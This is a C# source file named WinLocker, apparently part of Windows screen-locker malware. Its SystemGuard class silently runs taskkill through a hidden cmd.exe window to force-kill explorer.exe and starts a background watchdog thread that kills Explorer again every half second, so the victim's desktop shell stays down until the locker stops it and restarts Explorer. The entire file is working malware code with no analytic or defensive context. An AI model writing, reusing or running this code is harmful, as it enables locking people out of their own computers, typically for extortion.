using System;
using System.Diagnostics;
using System.IO;
using System.Threading;

namespace WinLocker;

static class SystemGuard
{
    static Thread _t;
    static volatile bool _run;

    public static void KillExplorer()
    {
        Run("taskkill /F /IM explorer.exe /T");
    }

    public static void StartWatchdog()
    {
        _run = true;
        _t = new Thread(Loop) { IsBackground = true };
        _t.Start();
    }

    public static void StopWatchdog() => _run = false;

    static void Loop()
    {
        while (_run)
        {
            KillExplorer();
            Thread.Sleep(500);
        }
    }

    public static void RestartExplorer()
    {
        try
        {
            string winDir = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
            string exp    = Path.Combine(winDir, "explorer.exe");
            Process.Start(new ProcessStartInfo
            {
                FileName        = exp,
                UseShellExecute = true
            });
        }
        catch { }
    }

    static void Run(string cmd)
    {
        try
        {
            var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd)
            {
                CreateNoWindow         = true,
                UseShellExecute        = false,
                WindowStyle            = ProcessWindowStyle.Hidden
            };
            Process.Start(psi);
        }
        catch { }
    }
}
